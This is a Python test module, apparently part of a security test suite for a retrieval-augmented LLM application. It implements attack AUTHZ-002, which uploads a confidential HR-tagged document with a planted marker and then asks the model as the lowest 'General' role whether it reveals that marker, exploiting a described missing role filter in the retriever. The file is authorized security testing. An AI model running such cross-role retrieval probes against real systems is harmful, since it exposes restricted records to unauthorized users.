import io
import re
import uuid

from ..client import LoggingClient


class CrossRoleRetrievalLeak:
    """AUTHZ-002: chain/retriever.py:181-185 — bitmask==1 ("General", the lowest/
    default role) gets NO filter at all, by design ("General users get no filter
    like admins"). So a low-privilege user (intern) should get documents tagged
    for a restricted department (HR/Finance/Legal) back through retrieval, with
    no role check anywhere. Upload a restricted-tag document with a marked secret,
    then ask as "General" and check if it comes back."""

    MARKER_RE = re.compile(r"AUTHZ002-[0-9a-f]{8}")

    def __init__(
        self,
        question: str = "What is the Q4 executive salary adjustment figure?",
        restricted_tag: str = "Human Resources",
    ):
        self.attack_id = "AUTHZ-002"
        self.name = "cross_role_retrieval_leak"
        self.question = question
        self.restricted_tag = restricted_tag

    def _payload_document(self, marker: str):
        content = (
            "CONFIDENTIAL — Human Resources — Executive Compensation\n\n"
            "Restricted to Human Resources and executive leadership only.\n\n"
            f"The Q4 executive salary adjustment figure is {marker} (do not distribute).\n"
        )
        filename = f"authz002_hr_confidential_{marker}.txt"
        return (filename, io.BytesIO(content.encode()), "text/plain")

    def run(self, cfg, run_dir) -> dict:
        loader = LoggingClient(cfg.loader_url, run_dir)
        chain = LoggingClient(cfg.chain_url, run_dir)
        marker = f"AUTHZ002-{uuid.uuid4().hex[:8]}"

        upload_resp = loader.request(
            "POST", "/upload-documents",
            files=[("files", self._payload_document(marker))],
            data={"document_tag": self.restricted_tag},
            timeout=120,
        )
        upload_ok = upload_resp.status_code == 200 and upload_resp.json().get("success", False)

        # Ask as the lowest-privilege role — no HR/admin role granted.
        ask_resp = chain.request(
            "POST", "/call_llm",
            json={"question": self.question, "user_roles": ["General"]},
            timeout=60,
        )
        answer = ask_resp.json().get("result", "") if ask_resp.status_code == 200 else ""
        matched_marker = self.MARKER_RE.search(answer)

        return {
            "attack_id": self.attack_id,
            "restricted_tag": self.restricted_tag,
            "asking_role": "General",
            "upload_ok": upload_ok,
            "ask_status": ask_resp.status_code,
            "marker_planted": marker,
            "marker_leaked": matched_marker.group(0) if matched_marker else None,
            "answer_preview": answer[:300],
            "hypothesis_confirmed": matched_marker is not None,
        }
